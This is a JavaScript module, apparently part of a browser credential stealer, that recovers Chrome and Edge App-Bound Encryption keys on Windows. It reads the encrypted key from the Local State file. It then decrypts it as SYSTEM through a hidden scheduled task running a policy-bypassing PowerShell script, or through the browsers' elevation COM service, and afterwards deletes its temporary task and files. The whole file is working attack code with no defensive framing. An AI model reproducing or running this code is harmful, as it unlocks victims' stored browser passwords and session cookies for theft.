import fs from "fs-extra";
import path from "path";
import os from "os";
import crypto from "crypto";
import { execFile } from "child_process";
import { promisify } from "util";
import { dpapiDecrypt, isAdmin } from "./win32.js";
import { log } from "./util.js";

const exec = promisify(execFile);
const cache = new Map();
const DPAPI_MAGIC = "d08c9ddf0115d1118c7a00c04fc297eb";

export function readAppBoundBlob(localStatePath) {
  try {
    const st = JSON.parse(fs.readFileSync(localStatePath, "utf8"));
    const b64 = st?.os_crypt?.app_bound_encrypted_key;
    if (!b64) return null;
    const raw = Buffer.from(b64, "base64");
    if (raw.subarray(0, 4).toString() !== "APPB") return null;
    return raw.subarray(4);
  } catch {
    return null;
  }
}

const isDpapi = (b) => b.length > 20 && b.readUInt32LE(0) === 1 && b.subarray(4, 20).toString("hex") === DPAPI_MAGIC;

// Format Chrome : [DWORD taille][WORD niveau][description][clé]
function extractKey(buf) {
  if (buf.length === 32) return buf;
  if (buf.length < 40) return null;
  if (buf.readUInt32LE(0) === 32) return buf.subarray(buf.length - 32);
  const tail = buf.subarray(buf.length - 32);
  return tail.length === 32 ? tail : null;
}

export async function unprotectAsSystem(blob) {
  const id = crypto.randomBytes(3).toString("hex");
  const inFile = path.join(os.tmpdir(), `abe_${id}.b64`);
  const outFile = path.join(os.tmpdir(), `abe_${id}.out`);
  const ps1 = path.join(os.tmpdir(), `abe_${id}.ps1`);

  await fs.writeFile(inFile, blob.toString("base64"));
  await fs.writeFile(
    ps1,
    `Add-Type -AssemblyName System.Security
$b=[Convert]::FromBase64String((Get-Content -Raw '${inFile}'))
$d=[System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,'LocalMachine')
[Convert]::ToBase64String($d)|Set-Content -NoNewline '${outFile}'
`
  );

  const task = `ABE_${id}`;
  const tr = `powershell -nop -w hidden -ep bypass -f "${ps1}"`;
  try {
    await exec("schtasks", ["/create", "/tn", task, "/tr", tr, "/sc", "once", "/st", "00:00", "/ru", "SYSTEM", "/rl", "HIGHEST", "/f"], { timeout: 15000 });
    await exec("schtasks", ["/run", "/tn", task], { timeout: 10000 });

    for (let i = 0; i < 40; i++) {
      await new Promise((r) => setTimeout(r, 250));
      if (fs.existsSync(outFile)) {
        const v = (await fs.readFile(outFile, "utf8")).trim();
        if (v) return Buffer.from(v, "base64");
      }
    }
    log("appbound: tâche SYSTEM exécutée mais sans sortie");
  } catch (e) {
    log(`appbound/schtasks: ${(e.stderr || e.message || "").toString().trim().split("\n")[0]}`);
  } finally {
    exec("schtasks", ["/delete", "/tn", task, "/f"]).catch(() => {});
    fs.remove(inFile).catch(() => {});
    fs.remove(outFile).catch(() => {});
    fs.remove(ps1).catch(() => {});
  }
  return null;
}

async function viaCom(blob) {
  const id = crypto.randomBytes(3).toString("hex");
  const inFile = path.join(os.tmpdir(), `com_${id}.b64`);
  const outFile = path.join(os.tmpdir(), `com_${id}.out`);
  const ps1 = path.join(os.tmpdir(), `com_${id}.ps1`);
  await fs.writeFile(inFile, blob.toString("base64"));

  await fs.writeFile(
    ps1,
    `$ErrorActionPreference='Stop'
$src=@'
using System;using System.Runtime.InteropServices;
[ComImport,Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"),InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
public interface IElevator{
 int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.LPWStr)]string a,[MarshalAs(UnmanagedType.LPWStr)]string b,[MarshalAs(UnmanagedType.LPWStr)]string c,[MarshalAs(UnmanagedType.LPWStr)]string d,[MarshalAs(UnmanagedType.LPWStr)]string e,uint f,out IntPtr g);
 int EncryptData([MarshalAs(UnmanagedType.BStr)]string p,uint l,[MarshalAs(UnmanagedType.BStr)]out string o,out uint er);
 int DecryptData([MarshalAs(UnmanagedType.BStr)]string p,uint l,[MarshalAs(UnmanagedType.BStr)]out string o,out uint er);}
'@
Add-Type -TypeDefinition $src
$prog=$args[0]
$clsid=(Get-ItemProperty "Registry::HKEY_CLASSES_ROOT\\$prog\\CLSID" -EA 0).'(default)'
$t=[Type]::GetTypeFromCLSID([Guid]$clsid)
$e=[Activator]::CreateInstance($t)
$b=[Convert]::FromBase64String((Get-Content -Raw '${inFile}'))
$o=$null;$er=0
$e.DecryptData([Convert]::ToBase64String($b),1,[ref]$o,[ref]$er)|Out-Null
if($o){[Convert]::ToBase64String([Convert]::FromBase64String($o))|Set-Content -NoNewline '${outFile}'}
`
  );

  for (const prog of ["ChromeElevationService.ChromeElevator", "EdgeElevationService.EdgeElevator"]) {
    try {
      await exec("powershell", ["-nop", "-w", "hidden", "-ep", "bypass", "-f", ps1, prog], { timeout: 20000 });
      if (fs.existsSync(outFile)) {
        const v = (await fs.readFile(outFile, "utf8")).trim();
        if (v) {
          await fs.remove(inFile).catch(() => {});
          await fs.remove(ps1).catch(() => {});
          await fs.remove(outFile).catch(() => {});
          return Buffer.from(v, "base64");
        }
      }
    } catch (e) {
      log(`appbound/com ${prog}: ${(e.stderr || e.message || "").toString().trim().split("\n")[0]}`);
    }
  }
  await fs.remove(inFile).catch(() => {});
  await fs.remove(ps1).catch(() => {});
  return null;
}

export async function appBoundKey(localStatePath) {
  if (cache.has(localStatePath)) return cache.get(localStatePath);
  cache.set(localStatePath, null);

  const blob = readAppBoundBlob(localStatePath);
  if (!blob) {
    log(`appbound: pas de clé App-Bound dans ${localStatePath}`);
    return null;
  }

  let key = null;
  if (isAdmin()) {
    const layer1 = await unprotectAsSystem(blob);
    if (layer1) {
      try {
        let plain = layer1;
        if (isDpapi(plain)) plain = dpapiDecrypt(plain);
        key = extractKey(plain);
        if (!key) log(`appbound: clé non extraite (${plain.length} octets)`);
      } catch (e) {
        log(`appbound: ${e.message}`);
      }
    }
  } else {
    log("appbound: non élevé, on tente le service COM");
  }

  if (!key) key = await viaCom(blob);
  if (key) log(`appbound: clé obtenue (${path.basename(path.dirname(localStatePath))})`);
  cache.set(localStatePath, key);
  return key;
}